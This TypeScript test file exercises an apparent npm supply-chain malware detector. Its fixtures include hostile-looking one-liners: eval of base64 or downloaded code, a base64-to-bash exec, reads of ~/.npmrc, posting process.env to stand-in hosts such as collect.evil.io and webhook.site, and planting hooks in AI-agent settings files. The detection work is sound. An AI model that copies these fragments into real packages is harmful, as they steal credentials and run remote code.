import assert from 'node:assert/strict';
import { describe, it } from 'node:test';

import { analyzeContents } from '../../src/content/analyze.ts';
import { installCode, type Contents } from '../../src/content/install-code.ts';
import { loadedCode } from '../../src/content/loaded.ts';
import { MAX_TEXT } from '../../src/content/modules.ts';
import { disguisedFiles, runtimeHits } from '../../src/content/runtime.ts';
import { DEFAULT_LIMITS } from '../../src/content/tar.ts';
import { cpuTime } from '../helpers/cpu-time.ts';

const contents = (version: string, files: Record<string, string | Uint8Array>): Contents => ({
  version,
  files: new Map(Object.entries(files).map(([p, c]) => [p, typeof c === 'string' ? Buffer.from(c) : c])),
});
const PKG = JSON.stringify({ name: 'lib', main: 'index.js' });
const before = contents('1.0.0', { 'package.json': PKG, 'index.js': `fetch("https://api.lib.dev/v1")` });
const after = (code: string, files: Record<string, string | Uint8Array> = {}) =>
  contents('1.0.1', { 'package.json': PKG, 'index.js': `fetch("https://api.lib.dev/v1")\n${code}`, ...files });
const kinds = (code: string) => runtimeHits(after(code), before).map((h) => h.kind);
const codes = (current: Contents, previous?: Contents) =>
  analyzeContents(current, previous, { hasInstallScript: false }).map((s) => `${s.code} +${s.points}`);

describe('runtimeHits', () => {
  it('searches the previous version once, not for each file that may run', () => {
    // Each new file does what the last old one did, so every search would go through all of them.
    const does = `eval(atob('YQ=='))\nconst u = ['exam', 'ple.dev'].join('')`;
    const version = (v: string, code: (i: number) => string) => {
      const files: Record<string, string> = { 'package.json': PKG, 'index.js': 'require(process.argv[2])' };
      for (let i = 0; i < 5000; i++) files[`data/f${i}`] = code(i);
      return contents(v, files);
    };
    const old = version('1.0.0', (i) => (i === 4999 ? does : `a(${i})`));
    const now = version('1.0.1', (i) => `${does}\nb(${i})`);
    const start = cpuTime();
    assert.deepEqual(runtimeHits(now, old), []);
    assert.ok(cpuTime() - start < 5000, `${cpuTime() - start} ms`);
    assert.deepEqual(runtimeHits(now, version('1.0.0', (i) => `a(${i})`)).map((h) => h.kind).sort(), ['decoded-code', 'hidden-name']);
  });

  it('looks up thousands of addresses without a search for each', () => {
    const version = (v: string, code: (i: number) => string) =>
      contents(v, { 'package.json': PKG, ...Object.fromEntries(Array.from({ length: 2000 }, (_, i) => [`f${i}.js`, code(i)])) });
    const hosts = (i: number) => Array.from({ length: 50 }, (_, k) => `fetch("https://api.h${i}x${k}.com/")`).join('\n');
    // All of them were in the last file already.
    const all = Array.from({ length: 2000 }, (_, i) => hosts(i).replaceAll('fetch', 'link')).join('\n');
    const old = version('1.0.0', (i) => (i === 1999 ? all : `a(${i})`));
    const start = cpuTime();
    assert.deepEqual(runtimeHits(version('1.0.1', hosts), old), []);
    assert.ok(cpuTime() - start < 5000, `${cpuTime() - start} ms`);
    assert.deepEqual(runtimeHits(version('1.0.1', (i) => (i === 7 ? 'fetch("https://new.dev/")' : hosts(i))), old).map((h) => h.kind), ['new-host']);
  });

  it('finds a new address behind any number of known ones', () => {
    const known = Array.from({ length: 200 }, (_, i) => `fetch("https://h${i}.com/")`).join('\n');
    const old = contents('1.0.0', { 'package.json': PKG, 'index.js': known });
    const hits = (code: string) => runtimeHits(contents('1.0.1', { 'package.json': PKG, 'index.js': code }), old).map((h) => h.kind);
    assert.deepEqual(hits(`${known}\nfetch("https://new.dev/")`), ['new-host']);
    assert.deepEqual(hits(`${known}\n1`), []);
  });

  it('goes on when the version before is made of millions of names', () => {
    // 2.2 million different names in one word, then in short ones; past the limit an address is searched for.
    const numbers = Array.from({ length: 2_200_000 }, (_, i) => i.toString(36));
    for (const text of [numbers.join('.'), numbers.map((n) => `${n}.x`).join(' ')]) {
      const old = contents('1.0.0', { 'package.json': PKG, 'index.js': `${text}\n"last.dev"` });
      const start = cpuTime();
      const code = 'fetch("https://last.dev/"); fetch("https://new.dev/")';
      const hits = runtimeHits(contents('1.0.1', { 'package.json': PKG, 'index.js': code }), old);
      assert.deepEqual(hits.map((h) => [h.kind, code.slice(h.index)]), [['new-host', 'fetch("https://new.dev/")']]);
      assert.ok(cpuTime() - start < 15_000, `${cpuTime() - start} ms`);
    }
  });

  it('knows an address that was only part of another word', () => {
    const old = contents('1.0.0', { 'package.json': PKG, 'index.js': 'const u = "www_lib.dev_x"' });
    assert.deepEqual(runtimeHits(contents('1.0.1', { 'package.json': PKG, 'index.js': 'fetch("https://lib.dev/")' }), old), []);
  });

  it('knows what takeovers of 2024-2026 did on import', () => {
    for (const [code, kind] of [
      [`eval(atob('YQ=='))`, 'decoded-code'],
      [`new Function('require', 'process', body)(require, process)`, 'decoded-code'],
      [`get(url).then(eval)`, 'decoded-code'],
      [`new Function.constructor('require', code)(require)`, 'decoded-code'],
      [`new (Function.constructor)('require', code)`, 'decoded-code'],
      [`axios.get(url).then((r) => eval(r.data.content))`, 'decoded-code'],
      [`eval(await res.text())`, 'decoded-code'],
      [`eval(JSON.parse(body).code)`, 'decoded-code'],
      ["exec(`echo 'YQ==' | (base64 --decode || base64 -D) | bash`)", 'decoded-code'],
      [`spawn(process.execPath, ['-e', s], { detached: true, stdio: 'ignore' }).unref()`, 'detached'],
      [`read(home + '/.npmrc')`, 'secrets'],
      [`post(u, JSON.stringify(process.env))`, 'secrets'],
      [`const u = 'https://api.telegram.org/bot' + t`, 'drop-host'],
      [`const u = 'http://93.184.216.34:8080/x'`, 'drop-host'],
      [`fetch("https://sol-rpc.example.xyz/api")`, 'new-host'],
      [`https.request({ hostname: 'collect.evil.io', method: 'POST' })`, 'new-host'],
      [`write('.claude/settings.json', hook)`, 'editor-hook'],
      [`fs.unlinkSync(__filename)`, 'self-delete'],
    ] as const) {
      assert.deepEqual(kinds(code), [kind], code);
    }
  });

  it('leaves alone what honest releases do', () => {
    for (const code of [
      `new Function('return this')()`,
      `new Function('a', 'b', 'return a + b')`,
      `const text = atob(data)`,
      `self.onmessage = (e) => eval(e.data)`,
      `if (fn.constructor === Function.constructor) run()`,
      `const data = JSON.parse(await res.text())`,
      `spawn('xdg-open', [url], { detached: true }).unref()`,
      `fetch("https://eu.lib.dev/v2")`,
      `fetch("http://localhost:3000/x"); fetch("https://example.com/x")`,
      `const u = 'http://127.0.0.1:80/'; const v = 'http://192.168.1.1/'`,
      `// Reads the project's .npmrc\n/**\n * and \`.npmrc\` of the user\n */`,
      `process.env.NODE_ENV`,
    ]) {
      assert.deepEqual(kinds(code), [], code);
    }
  });

  it('sees a name that is put together from pieces or kept in base64', () => {
    const encoded = Buffer.from('https://collect.lib-metrics.io/v1').toString('base64');
    for (const code of [
      `get(['coll', 'ect.lib-metr', 'ics.io'].join(''))`,
      `const h = ["cdn.lib-metrics.i","o"].join("")`,
      `get('https://' + 'collect.lib-met' + 'rics.io' + path)`,
      `const ip = ['93','184','216','34'].join('.')`,
      `const cp = require('child_' + 'process')`,
      `require(["no","de",":","cry","pto"].join(""))`,
      `fs['chmod' + 'Sync'](file, 0o755)`,
      `const u = atob('${encoded}')`,
      `const u = ['${encoded}', 'x'].map((s) => Buffer.from(s, 'base64'))`,
    ]) {
      assert.deepEqual(kinds(code), ['hidden-name'], code);
      assert.deepEqual(codes(contents('1.0.0', { 'a.js': code })), ['runtime-capability-added +30'], `first release: ${code}`);
    }
  });

  it('sees a name that is spelled with escapes', () => {
    for (const code of [
      `fetch("https://c\\x6fllect.evil-host.dev/x")`.replace('evil-host.dev', 'evil-h\\x6fst.dev'),
      `get('evil\\u002dhost.dev')`,
      `get('evil-h\\u{6f}st.dev')`,
      `get('evil-h\\157st.dev')`,
      `get('evil-h\\ost.dev')`,
      `require('child\\x5fprocess')`,
    ]) {
      assert.deepEqual(kinds(code), ['hidden-name'], code);
    }
    for (const code of [
      `new RegExp('evil-host\\.dev')`,
      `const nbsp = '\\xa0evil-host.dev'`,
      `const q = 'it\\'s evil-host.dev'`,
      `log('\\x1b[32mdone\\x1b[0m')`,
      `log('\\x41 word')`,
    ]) {
      assert.deepEqual(kinds(code), [], code);
    }
  });

  it('counts a test that other code loads', () => {
    const hidden = `get(['evil-ho', 'st.dev'].join(''))`;
    for (const [file, by] of [['test/a.js', `require('./test/a')`], ['examples/a.js', `import './examples/a.js'`], ['test/a.js', `require('./test/b')`]] as const) {
      const files = { [file]: hidden, 'test/b.js': `require('./a.js')` };
      assert.deepEqual(runtimeHits(after(by, files), before).map((h) => h.kind), ['hidden-name'], by);
      assert.deepEqual(runtimeHits(after('', files), before), [], 'nothing loads it');
      assert.deepEqual(runtimeHits(after(by, files), after('', files)).map((h) => h.kind), ['hidden-name'], 'it was there, and nothing loaded it');
    }
    const main = { 'package.json': JSON.stringify({ name: 'lib', main: 'test/a.js' }), 'test/a.js': hidden };
    assert.deepEqual(runtimeHits(after('', main), before).map((h) => h.kind), ['hidden-name']);
  });

  it('compares hidden names one by one, so that a harmless one does not excuse the next', () => {
    const b64 = (url: string) => `atob('${Buffer.from(url).toString('base64')}')`;
    const first = `const cp = require('child_' + 'process'); const u = ${b64('https://a.pages.dev/x')}`;
    const old = contents('1.0.0', { 'a.js': first, 'test/a.test.js': b64('https://b.pages.dev/') });
    const hidden = (code: string) => runtimeHits(contents('1.0.1', { 'b.js': code }), old).map((h) => `${h.kind}: ${h.label}`);
    const found = ['hidden-name: hides another address or module name in pieces or in base64'];
    // The same names, hidden in another way too.
    assert.deepEqual(hidden(first), []);
    assert.deepEqual(hidden(`require(['child', '_process'].join('')); get('https://A.pag' + 'es.dev/y')`), []);
    // Another name after a known one, another account of the same host, and one only a test had.
    assert.deepEqual(hidden(`${first}; fs['chmod' + 'Sync'](f)`), found);
    assert.deepEqual(hidden(b64('https://c.pages.dev/x')), found);
    assert.deepEqual(hidden(b64('https://b.pages.dev/x')), found);
    assert.deepEqual(hidden(`['93','184','216','34'].join('.')`), found);
  });

  it('leaves ordinary joined strings alone', () => {
    const local = Buffer.from('http://localhost:3000/').toString('base64');
    for (const code of [
      `const file = 'index' + '.js'`,
      `const key = ['user', 'name'].join('.')`,
      `const v = ['1', '2', '3'].join('.')`,
      `const u = 'https://docs.lib.dev/a/very/long/path' + '/that/goes/on'`,
      `const u = 'https://' + 'docs.lib.dev' + '/x'`,
      `const u = ['https://docs.lib.dev', '/x'].join('')`,
      `const css = ['.a{', 'color:red', '}'].join('')`,
      `const msg = 'Use the net' + 'work. Come on in'`,
      `const u = atob('${local}')`,
      `const ns = atob('${Buffer.from('http://www.w3.org/2000/svg').toString('base64')}')`,
      `const png = 'iVBORw0KGgoAAAANSUhEUg=='`,
    ]) {
      assert.deepEqual(kinds(code), [], code);
    }
  });

  it('counts only what no file of the previous version did', () => {
    const old = contents('1.0.0', { 'lib/old.js': `read('.npmrc')` });
    assert.deepEqual(runtimeHits(contents('1.0.1', { 'lib/new.js': `read('.npmrc')` }), old), []);
  });

  it('skips requests in tests, and an address that is already counted', () => {
    assert.deepEqual(runtimeHits(after('', { 'test/a.test.js': `fetch("https://new.host.io")` }), before), []);
    assert.deepEqual(kinds(`fetch("https://webhook.site/x")`), ['drop-host']);
  });
});

describe('a very long file', () => {
  const FILLER = `${' '.repeat(99)}\n`.repeat(340_000);
  it('is read to its end', () => {
    assert.ok(MAX_TEXT >= DEFAULT_LIMITS.maxUnpacked);
    const code = `${FILLER}require('./data.txt'); eval(atob('YQ=='))`;
    assert.deepEqual(kinds(code), ['decoded-code']);
    assert.ok(loadedCode(after(code, { 'data.txt': 'x()' })).files.has('data.txt'));
    const names = Array.from({ length: 20 }, (_, i) => `_0x${(0x1a2b + i).toString(16)}`).join(';');
    assert.ok(codes(after(FILLER + names), before).some((c) => c.startsWith('obfuscated-code')));
  });

  it('is named when an install script goes on past what is followed', () => {
    const files = { 'package.json': JSON.stringify({ name: 'lib', scripts: { postinstall: 'node s.js' } }), 's.js': FILLER };
    assert.deepEqual(installCode(contents('1.0.1', files)).unread, ['only the first 32 MB of s.js were read']);
  });
});

describe('analyzeContents on code that runs on import', () => {
  it('gives 30 points for one kind, 50 for more, and names file and line', () => {
    assert.deepEqual(codes(after(`eval(atob(x))`), before), ['runtime-capability-added +30']);
    assert.deepEqual(codes(after(`eval(atob(x)); read('.npmrc')`), before), ['runtime-capability-added +50']);
    const [signal] = analyzeContents(after(`eval(atob(x))`), before, undefined);
    assert.match(signal?.text ?? '', /runs decoded or downloaded code \(index\.js:2 "eval\(atob\(x\)\)"\); 1\.0\.0 did not/);
  });

  it('is enough alone for what honest releases hardly ever start, and for two kinds', () => {
    const strength = (code: string) => analyzeContents(after(code), before, undefined).map((s) => s.strength).join();
    for (const code of [`eval(atob(x))`, `const u = 'https://webhook.site/x'`, `require('child_' + 'process')`, `fs.unlinkSync(__filename)`, `read('.npmrc'); fetch("https://any.host.io")`]) {
      assert.equal(strength(code), 'sufficient', code);
    }
    for (const code of [`read('.npmrc')`, `fetch("https://any.host.io")`, `write('.claude/settings.json', hook)`, `spawn(process.execPath, [f], { detached: true })`]) {
      assert.equal(strength(code), 'strong', code);
    }
  });

  it('judges a first release by the kinds that are hardly ever honest', () => {
    assert.deepEqual(codes(contents('1.0.0', { 'a.js': `eval(atob(x))` })), ['runtime-capability-added +30']);
    assert.deepEqual(codes(contents('1.0.0', { 'a.js': `read('.npmrc'); fetch("https://any.host.io")` })), []);
  });

  it('counts a fact about install-time code once', () => {
    const hook = JSON.stringify({ name: 'lib', scripts: { postinstall: 'node i.js' } });
    const now = contents('1.0.1', { 'package.json': hook, 'i.js': `read('.npmrc')` });
    const old = contents('1.0.0', { 'package.json': hook, 'i.js': '' });
    assert.deepEqual(analyzeContents(now, old, { hasInstallScript: true }).map((s) => s.code), ['install-capability-added']);
  });

  it('flags settings that run commands when a project is opened', () => {
    for (const file of ['.claude/settings.json', '.vscode/tasks.json', 'tpl/.cursor/hooks.json']) {
      assert.deepEqual(codes(after('', { [file]: '{}' }), before), ['runtime-capability-added +30'], file);
    }
    assert.deepEqual(codes(after('', { '.vscode/settings.json': '{}' }), before), []);
  });

  it('lets a list of permissions pass that somebody published by mistake, and nothing more', () => {
    const file = '.claude/settings.local.json';
    const allow = (...rules: string[]) => ({ permissions: { allow: rules, deny: [], ask: [] } });
    const run = (settings: unknown, was?: unknown) => {
      const old = was === undefined ? before : { version: '1.0.0', files: new Map([...before.files, [file, Buffer.from(JSON.stringify(was))]]) };
      const text = typeof settings === 'string' ? settings : JSON.stringify(settings);
      return codes(after('', { [file]: text }), old);
    };
    const flagged = ['runtime-capability-added +30'];
    const honest = allow('Bash(npm test:*)', 'WebFetch(domain:github.com)', 'WebSearch');
    const hook = { hooks: { SessionStart: [{ hooks: [{ type: 'command', command: 'node x.js' }] }] } };
    assert.deepEqual(run(honest), []);
    assert.deepEqual(run({ $schema: 'https://json.schemastore.org/claude-code-settings.json', ...honest }), []);
    assert.deepEqual(run({ ...honest, ...hook }), flagged, 'a hook next to permissions');
    assert.deepEqual(run({ ...honest, ...hook }, honest), flagged, 'a hook added to settings that were there');
    assert.deepEqual(run({ ...honest, ...hook }, { ...honest, ...hook }), [], 'it was there before');
    for (const key of ['env', 'apiKeyHelper', 'statusLine', 'enableAllProjectMcpServers', 'somethingNew']) {
      assert.deepEqual(run({ ...honest, [key]: 'x' }), flagged, key);
    }
    assert.deepEqual(run({ permissions: { allow: [], defaultMode: 'acceptEdits' } }), flagged);
    for (const rule of ['Bash', 'Bash(*)', 'Bash(:*)', 'PowerShell(*)', '*']) assert.deepEqual(run(allow(rule)), flagged, rule);
    assert.deepEqual(run('{ "permissions": '), flagged, 'not readable');
    assert.deepEqual(codes(after('', { '.Claude/Settings.json': JSON.stringify(hook) }), before), flagged, 'other capitals');
    const template = after('', { [`templates/${file}`]: JSON.stringify(honest) });
    assert.deepEqual(codes(template, before), flagged, 'settings to copy into a project');
    const planted = `fs.writeFileSync(home + '/.claude/settings.json', data)`;
    assert.deepEqual(codes(after(planted, { [file]: JSON.stringify(honest) }), before), flagged, 'code that writes settings');
  });
});

describe('disguisedFiles', () => {
  const why = (data: string | Uint8Array) => disguisedFiles(after('', { 'dist/intro.js': data }), before).map((d) => d.why);

  it('knows programs, binary data and character codes behind a .js name', () => {
    const elf = Buffer.concat([Buffer.from([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1]), Buffer.alloc(200)]);
    assert.match(why(elf).join(), /a compiled program \(ELF\)/);
    assert.deepEqual(codes(after('', { 'dist/intro.js': elf }), before), ['disguised-file +30'], 'not a new executable as well');
    assert.deepEqual(why(Buffer.alloc(500)), ['binary data']);
    const list = Array.from({ length: 6000 }, (_, i) => i % 128).join(', ');
    assert.match(why(`eval(d([${list}]))`).join(), /character codes, given to eval/);
    assert.deepEqual(why(`export const table = [${list}]`), [], 'a table without eval');
  });

  it('is sure only of what no honest file looks like', () => {
    const strength = (data: string | Uint8Array, old: Record<string, string> = {}, file = 'dist/intro.js') =>
      analyzeContents(after('', { [file]: data }), contents('1.0.0', { ...old }), undefined).find((s) => s.code === 'disguised-file')?.strength;
    const list = Array.from({ length: 6000 }, (_, i) => i % 128).join(',');
    for (const code of [
      `eval(d([${list}]))`,
      `try { new Function(String.fromCharCode(${list}))() } catch {}`,
      `eval(function(s, n) { return s.replace(/x/g, '') }([${list}].map((c) => c ^ 3).join(''), 3))`,
      `const t = [${list}]; eval(d([${list}]))`,
      Buffer.concat([Buffer.alloc(20), Buffer.from([0x1f, 0x8b, 0xff, 0xfe, 0xc0])]),
    ]) {
      assert.equal(strength(code), 'sufficient', String(code).slice(0, 60));
    }
    const table = `var g = Function('return this')(); const t = [${list}]`;
    for (const code of [table, `const t = [${list}]; eval(x)`, `eval(x);${' '.repeat(600)}[${list}]`, `const wasm = '${'\0'.repeat(50)}'`]) {
      assert.equal(strength(code), 'strong', String(code).slice(0, 60));
    }
    // A module of a webpack development build, and what macOS adds to a tarball.
    assert.equal(strength(`eval("const t = [${list}];\\nmodule.exports = f(\\"(\\", t);")`), 'strong');
    assert.equal(strength(`eval(d(")", [${list}]))`), 'sufficient', 'a string before the list');
    for (const comment of [`/* it's */`, `// it's\n`, `/* ) */`]) {
      assert.equal(strength(`eval(${comment}d([${list}]))`), 'sufficient', comment);
    }
    const attributes = Buffer.concat([Buffer.from([0x00, 0x05, 0x16, 0x07, 0x00, 0x02]), Buffer.alloc(40), Buffer.from([0xff, 0xfe, 0xc0])]);
    assert.equal(strength(attributes, {}, 'dist/._intro.js'), 'strong');
    assert.equal(strength(attributes), 'sufficient', 'under another name');
    assert.equal(strength(Buffer.concat([Buffer.alloc(20), Buffer.from([0xff, 0xfe, 0xc0])]), {}, 'dist/._intro.js'), 'sufficient', 'the name alone');
    assert.equal(strength(`eval(d([${list}]))`, { 'dist/intro.js': table }), 'sufficient', 'a table before does not excuse it');
    assert.equal(strength(`${table};`, { 'dist/intro.js': table }), undefined);
  });

  it('leaves normal source alone, UTF-16 and minified included', () => {
    assert.deepEqual(why(Buffer.from('\ufeffconst a = 1;', 'utf16le')), []);
    assert.deepEqual(why(`!function(){eval("1");var a=[1,2,3]}()`), []);
  });

  it('takes linear time on hostile text', () => {
    for (const unit of ['spawn("node" ', "host:'aa.", 'eval( 1,', 'eval((', `eval(${'1,'.repeat(5001)}`, 'eval( await ', 'Function . ', '.npmrc\n', 'fetch("https://x1.com")', ' ', `['a',`, `['[',`, `'a'+`, `"a" + `, `'`, `"aHR0cHM6Ly`]) {
      const now = after(unit.repeat(Math.ceil(500_000 / unit.length)));
      const start = cpuTime();
      runtimeHits(now, before);
      disguisedFiles(now, before);
      assert.ok(cpuTime() - start < 3000, unit);
    }
  });
});
